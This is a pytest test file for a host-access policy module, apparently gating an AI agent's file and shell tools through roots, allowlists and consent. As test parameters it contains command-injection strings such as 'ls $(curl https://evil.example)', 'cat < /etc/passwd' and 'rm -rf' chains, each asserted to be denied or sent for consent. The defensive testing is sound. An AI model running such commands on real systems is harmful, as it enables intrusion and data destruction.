"""The policy file, canonicalisation and the deny-by-default decision.

L1: a canonicalised path outside every root is denied (including `..` and a
symlink escape). L2: a read-only root never receives a write, consent
notwithstanding — the refusal is a denial and never offers the consent channel.
"""

from __future__ import annotations

import os
from pathlib import Path

import pytest

from cortex.hostaccess.policy import (
    AccessPolicy,
    PolicyDecision,
    PolicyError,
    Root,
    decide,
    load_policy,
)
from tests.unit.hostaccess.conftest import write_policy


@pytest.fixture
def roots(tmp_path: Path) -> tuple[Path, Path, Path]:
    """A writable root, a read-only root and a directory outside both."""
    writable = tmp_path / "project"
    read_only = tmp_path / "documents"
    outside = tmp_path / "elsewhere"
    for directory in (writable, read_only, outside):
        directory.mkdir()
    (writable / "notes.txt").write_text("hello")
    (read_only / "archive.txt").write_text("frozen")
    (outside / "secret.txt").write_text("no")
    return writable, read_only, outside


def _write_policy(
    path: Path,
    writable: Path,
    read_only: Path,
    *,
    shell_allowlist: str = "[git, ls, cat]",
    shell_exec: str | None = None,
    require_consent: str = "[write, delete, shell-other]",
) -> Path:
    return write_policy(
        path,
        [writable, (read_only, True)],
        shell_allowlist=shell_allowlist,
        shell_exec=shell_exec,
        require_consent=require_consent,
    )


@pytest.fixture
def policy_path(tmp_path: Path, roots: tuple[Path, Path, Path]) -> Path:
    writable, read_only, _ = roots
    return _write_policy(tmp_path / "policy.yaml", writable, read_only)


@pytest.fixture
def policy(policy_path: Path) -> AccessPolicy:
    return load_policy(policy_path)


def test_roots_are_canonicalised_at_load(tmp_path: Path, roots: tuple[Path, Path, Path]):
    """A hand-written `..` in a root is resolved once, at load, not per request."""
    writable, _, _ = roots
    path = tmp_path / "policy.yaml"
    convoluted = writable / ".." / writable.name
    path.write_text(f"version: 1\nroots:\n  - path: {convoluted}\n")

    loaded = load_policy(path)

    assert loaded.roots == (Root(path=writable.resolve()),)


def test_optional_keys_default_to_empty(tmp_path: Path, roots: tuple[Path, Path, Path]):
    """Deny by default: an absent allowlist or consent category allows nothing."""
    writable, _, _ = roots
    path = tmp_path / "policy.yaml"
    path.write_text(f"version: 1\nroots:\n  - path: {writable}\n")

    loaded = load_policy(path)

    assert loaded.shell_allowlist == frozenset()
    assert loaded.shell_exec == frozenset()
    assert loaded.require_consent == frozenset()


@pytest.mark.parametrize("tool", ["file_read", "grep"])
def test_a_path_inside_a_root_is_allowed(policy: AccessPolicy, roots, tool):
    """A read of a file under a declared root is allowed without a question."""
    writable, _, _ = roots
    target = writable / "notes.txt"

    decision = decide(policy, tool, {"path": str(target)})

    assert decision.allowed is True
    assert decision.needs_consent is False
    assert decision.target == str(target.resolve())
    assert decision.category is None


def test_a_path_outside_every_root_is_denied(policy: AccessPolicy, roots):
    """L1: `/etc/passwd` (or any path outside the roots) is a denial, named."""
    _, _, outside = roots
    target = outside / "secret.txt"

    decision = decide(policy, "file_read", {"path": str(target)})

    assert decision.allowed is False
    assert decision.needs_consent is False
    assert decision.target == str(target.resolve())
    assert str(target.resolve()) in decision.reason


def test_a_dotdot_escape_is_denied(policy: AccessPolicy, roots):
    """`root/../elsewhere` canonicalises outside the root, so it is denied."""
    writable, _, outside = roots
    target = f"{writable}/../{outside.name}/secret.txt"

    decision = decide(policy, "file_read", {"path": target})

    assert decision.allowed is False
    assert decision.needs_consent is False


def test_symlink_escape_is_denied(policy: AccessPolicy, roots):
    """A symlink inside a root pointing outside is resolved, then denied (L1)."""
    writable, _, outside = roots
    link = writable / "escape.txt"
    os.symlink(outside / "secret.txt", link)

    decision = decide(policy, "file_read", {"path": str(link)})

    assert decision.allowed is False
    assert decision.target == str((outside / "secret.txt").resolve())


def test_a_relative_path_is_denied(policy: AccessPolicy):
    """Relative paths resolve against the sidecar's cwd, which is not an authority."""
    decision = decide(policy, "file_read", {"path": "notes.txt"})

    assert decision.allowed is False
    assert decision.needs_consent is False
    assert "absolute" in decision.reason


@pytest.mark.parametrize("args", [{}, {"path": ""}, {"path": 7}, {"path": None}])
def test_a_missing_or_non_string_path_is_denied(policy: AccessPolicy, args):
    """No path means no target: denied without a consent offer."""
    decision = decide(policy, "file_read", args)

    assert decision.allowed is False
    assert decision.needs_consent is False


def test_read_only_root_refuses_a_write_even_with_consent(policy: AccessPolicy, roots):
    """L2: the read-only refusal never enters the consent branch.

    `decide` is where the refusal is made; `needs_consent=False` is the proof
    that a consent grant cannot flip it (the service's denied branch runs).
    """
    _, read_only, _ = roots

    decision = decide(policy, "file_write", {"path": str(read_only / "new.txt"), "content": "x"})

    assert decision.allowed is False
    assert decision.needs_consent is False
    assert "read-only" in decision.reason


def test_a_read_only_root_wins_over_a_broader_writable_root(tmp_path: Path):
    """L2 is absolute: a nested read-only grant is not widened by its parent."""
    parent = tmp_path / "home"
    child = parent / "documents"
    child.mkdir(parents=True)
    path = tmp_path / "policy.yaml"
    path.write_text(
        f"""version: 1
roots:
  - path: {parent}
  - path: {child}
    read_only: true
"""
    )

    decision = decide(
        load_policy(path), "file_write", {"path": str(child / "new.txt"), "content": "x"}
    )

    assert decision.allowed is False
    assert decision.needs_consent is False
    assert "read-only" in decision.reason


def test_a_write_inside_a_writable_root_needs_consent(policy: AccessPolicy, roots):
    """`require_consent: [write]` turns an in-root write into a consent question."""
    writable, _, _ = roots

    decision = decide(policy, "file_write", {"path": str(writable / "new.txt"), "content": "x"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "write"


def test_a_write_is_allowed_when_the_write_category_is_off(tmp_path, roots):
    """Without the category the policy permits the write outright."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml", writable, read_only, require_consent="[delete]"
    )

    decision = decide(
        load_policy(path), "file_write", {"path": str(writable / "new.txt"), "content": "x"}
    )

    assert decision.allowed is True
    assert decision.needs_consent is False


def test_a_simple_allowlisted_command_is_allowed(policy: AccessPolicy):
    """The allowlist authorises a simple command: nothing to parse, nothing to ask."""
    decision = decide(policy, "shell", {"command": "cat notes.txt"})

    assert decision.allowed is True
    assert decision.needs_consent is False
    assert decision.target == "cat notes.txt"


@pytest.mark.parametrize(
    "command",
    [
        "cat notes.txt && rm -rf /tmp/x",
        "ls ; id",
        "ls | wc -l",
        "ls & id",
        "ls $(curl https://evil.example)",
        "ls `id`",
        "ls > /tmp/x",
        "cat < /etc/passwd",
        "{ ls; id; }",
        "(ls; id)",
        "ls\nid",
    ],
)
def test_a_compound_command_is_never_authorised_by_its_first_program(
    policy: AccessPolicy, command: str
):
    """L3/AC-4: the allowlist authorises a simple command, never a compound one.

    Every witness starts with an allowlisted head (`cat`, `ls`), so a decision
    that reads only the first token says `allowed` — the payload after the
    metacharacter is what the first token must not launder. The question is the
    `shell-other` consent, not the delete one: `ls` is the program, not `rm`.
    """
    decision = decide(policy, "shell", {"command": command})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "shell-other"
    assert decision.target == command


def test_a_compound_command_is_denied_when_the_category_is_off(tmp_path, roots):
    """Without `shell-other` a compound command is a refusal, not a question."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml", writable, read_only, require_consent="[delete]"
    )

    decision = decide(load_policy(path), "shell", {"command": "ls ; id"})

    assert decision.allowed is False
    assert decision.needs_consent is False


def test_a_quoted_metacharacter_is_an_argument_not_a_compound_command(tmp_path, roots):
    """Quote state: a metacharacter inside quotes is data, so the command is simple.

    Single quotes are literal. Double quotes still expand `$` and a backtick,
    so those two stay metacharacters there (a quoted `|` does not).
    """
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_allowlist="[grep]",
        require_consent="[delete, shell-other]",
    )
    loaded = load_policy(path)

    for command in ("grep 'a|b' file", 'grep "a|b" file'):
        decision = decide(loaded, "shell", {"command": command})
        assert decision.allowed is True, command

    substitution = decide(loaded, "shell", {"command": 'grep "$(id)" file'})
    assert substitution.allowed is False
    assert substitution.category == "shell-other"


def test_an_allowlisted_program_is_allowed(policy: AccessPolicy):
    """`git status` is on the allowlist: no question, exact command as target."""
    decision = decide(policy, "shell", {"command": "  git status "})

    assert decision.allowed is True
    assert decision.needs_consent is False
    assert decision.target == "git status"


def test_an_allowlisted_program_is_recognised_by_its_basename(policy: AccessPolicy):
    """`/usr/bin/git` is the same program as `git` — the path is not a loophole."""
    decision = decide(policy, "shell", {"command": "/usr/bin/git log"})

    assert decision.allowed is True
    assert decision.target == "/usr/bin/git log"


def test_a_shell_command_outside_the_allowlist_needs_consent(policy: AccessPolicy):
    """`curl …` is neither allowlisted nor destructive: the `shell-other` question."""
    decision = decide(policy, "shell", {"command": "curl https://example.com"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "shell-other"


def test_a_shell_command_outside_the_allowlist_is_denied_without_the_category(tmp_path, roots):
    """No consent category enabled for it means the answer is no, not a question."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml", writable, read_only, require_consent="[write]"
    )

    decision = decide(load_policy(path), "shell", {"command": "curl https://example.com"})

    assert decision.allowed is False
    assert decision.needs_consent is False


def test_a_delete_program_needs_consent_even_when_allowlisted(tmp_path, roots):
    """`delete` gates the destructive programs even when the program is allowed."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_allowlist="[rm, ls]",
        require_consent="[delete, shell-other]",
    )

    decision = decide(load_policy(path), "shell", {"command": "rm -rf /tmp/x"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "delete"


def test_a_delete_program_outside_the_allowlist_is_gated_by_delete(tmp_path, roots):
    """A destructive program is caught by `delete` before the allowlist is consulted."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml", writable, read_only, require_consent="[delete]"
    )

    decision = decide(load_policy(path), "shell", {"command": "rm -rf /tmp/x"})

    assert decision.needs_consent is True
    assert decision.category == "delete"


def test_a_shell_exec_program_needs_consent_despite_the_allowlist(tmp_path, roots):
    """A program can run other code: naming it in `shell_exec` withdraws the grant.

    `python3` is on the allowlist here, so a decision that only reads the
    allowlist allows `python3 -c '…'` and the code inside it runs silently.
    """
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_allowlist="[python3, cat]",
        shell_exec="[python3]",
    )

    decision = decide(load_policy(path), "shell", {"command": "python3 -c 'import os'"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "shell-exec"
    assert "python3" in decision.reason


def test_a_shell_exec_program_is_recognised_by_its_basename(tmp_path, roots):
    """`/usr/bin/python3` is the same program as `python3` — the path is no loophole."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_exec="[python3]",
    )

    decision = decide(load_policy(path), "shell", {"command": "/usr/bin/python3 -c 'x'"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "shell-exec"


def test_an_allowlisted_program_outside_shell_exec_is_still_allowed(tmp_path, roots):
    """The default empty `shell_exec` changes nothing: an allowlisted program runs."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_allowlist="[cat, python3]",
        shell_exec="[python3]",
    )

    decision = decide(load_policy(path), "shell", {"command": "cat notes.txt"})

    assert decision.allowed is True
    assert decision.needs_consent is False


def test_a_compound_command_headed_by_a_shell_exec_program_is_shell_other(tmp_path, roots):
    """The simple-command check runs first: the shape decides, not the program."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_exec="[python3]",
    )

    decision = decide(load_policy(path), "shell", {"command": "python3 -c 'x' ; id"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "shell-other"


def test_a_program_in_both_lists_is_never_silently_allowed(tmp_path, roots):
    """`shell_exec` wins over `shell_allowlist`: the owner asked to be told."""
    writable, read_only, _ = roots
    path = _write_policy(
        tmp_path / "policy.yaml",
        writable,
        read_only,
        shell_allowlist="[pytest, cat]",
        shell_exec="[pytest]",
    )

    decision = decide(load_policy(path), "shell", {"command": "pytest tests"})

    assert decision.allowed is False
    assert decision.needs_consent is True
    assert decision.category == "shell-exec"
    assert decision.target == "pytest tests"


@pytest.mark.parametrize(
    "args",
    [
        {},
        {"command": ""},
        {"command": "   "},
        {"command": 7},
        {"command": '"unclosed'},
    ],
)
def test_a_missing_or_unparseable_command_is_denied(policy: AccessPolicy, args):
    """No program to classify means no authority."""
    decision = decide(policy, "shell", args)

    assert decision.allowed is False
    assert decision.needs_consent is False


def test_a_working_dir_outside_the_roots_is_denied(policy: AccessPolicy, roots):
    """The shell's cwd is an access target too: outside every root is a denial."""
    _, _, outside = roots

    decision = decide(policy, "shell", {"command": "ls", "working_dir": str(outside)})

    assert decision.allowed is False
    assert decision.needs_consent is False
    assert str(outside.resolve()) in decision.reason


def test_a_working_dir_inside_a_root_is_allowed(policy: AccessPolicy, roots):
    """An in-root cwd does not block an allowlisted program."""
    writable, _, _ = roots

    decision = decide(policy, "shell", {"command": "ls", "working_dir": str(writable)})

    assert decision.allowed is True


def test_an_unknown_tool_is_denied(policy: AccessPolicy):
    """`decide` is total: an unknown tool is a denial, never an exception."""
    decision = decide(policy, "web_search", {"query": "x"})

    assert decision.allowed is False
    assert decision.needs_consent is False
    assert "web_search" in decision.reason


@pytest.mark.parametrize(
    "tool,args",
    [
        ("file_read", {}),
        ("shell", {}),
        ("shell", {"command": "ls", "working_dir": "relative"}),
        ("shell", {"command": "ls", "working_dir": ""}),
        ("file_write", {"path": "/"}),
        ("nope", None),
    ],
)
def test_decide_never_raises_for_bad_tool_or_args(policy: AccessPolicy, tool, args):
    """Every malformed shape is an answer, so the service never crashes on input."""
    decision = decide(policy, tool, args)  # type: ignore[arg-type]

    assert isinstance(decision, PolicyDecision)
    assert decision.needs_consent is False or decision.allowed is False


@pytest.mark.parametrize(
    "body",
    [
        "version: 2\nroots: []\n",
        "roots: []\n",
        "- just\n- a list\n",
        "version: 1\nunexpected: true\nroots: []\n",
        "version: 1\nroots:\n  - /home/u\n",
        "version: 1\nroots:\n  - path: relative/dir\n",
        "version: 1\nroots:\n  - path: /nonexistent-root-for-policy-tests-1234\n",
        "version: 1\nroots:\n  - path: {root}\n    read_only: 3\n",
        "version: 1\nroots: []\nrequire_consent: [everything]\n",
        "version: 1\nroots: []\nshell_allowlist: [7]\n",
        "version: 1\nroots: []\nshell_exec: pytest\n",
        "version: 1\nroots: []\nshell_exec: [7]\n",
        'version: 1\nroots: []\nshell_exec: [""]\n',
        "version: 1\nroots: [\n",
    ],
)
def test_a_malformed_policy_raises_naming_the_file(tmp_path, roots, body):
    """Fail closed and loudly: every malformed file names itself and the problem."""
    writable, _, _ = roots
    path = tmp_path / "policy.yaml"
    path.write_text(body.format(root=writable))

    with pytest.raises(PolicyError) as raised:
        load_policy(path)

    assert str(path) in str(raised.value)
    assert str(raised.value).strip() != str(path)


def test_a_missing_policy_raises(tmp_path):
    """A missing file is a `PolicyError`, not an empty policy — deny by default."""
    path = tmp_path / "absent.yaml"

    with pytest.raises(PolicyError) as raised:
        load_policy(path)

    assert str(path) in str(raised.value)


def test_an_unreadable_policy_raises(tmp_path):
    """A path that is not a readable file fails closed, naming itself."""
    with pytest.raises(PolicyError) as raised:
        load_policy(tmp_path)

    assert str(tmp_path) in str(raised.value)
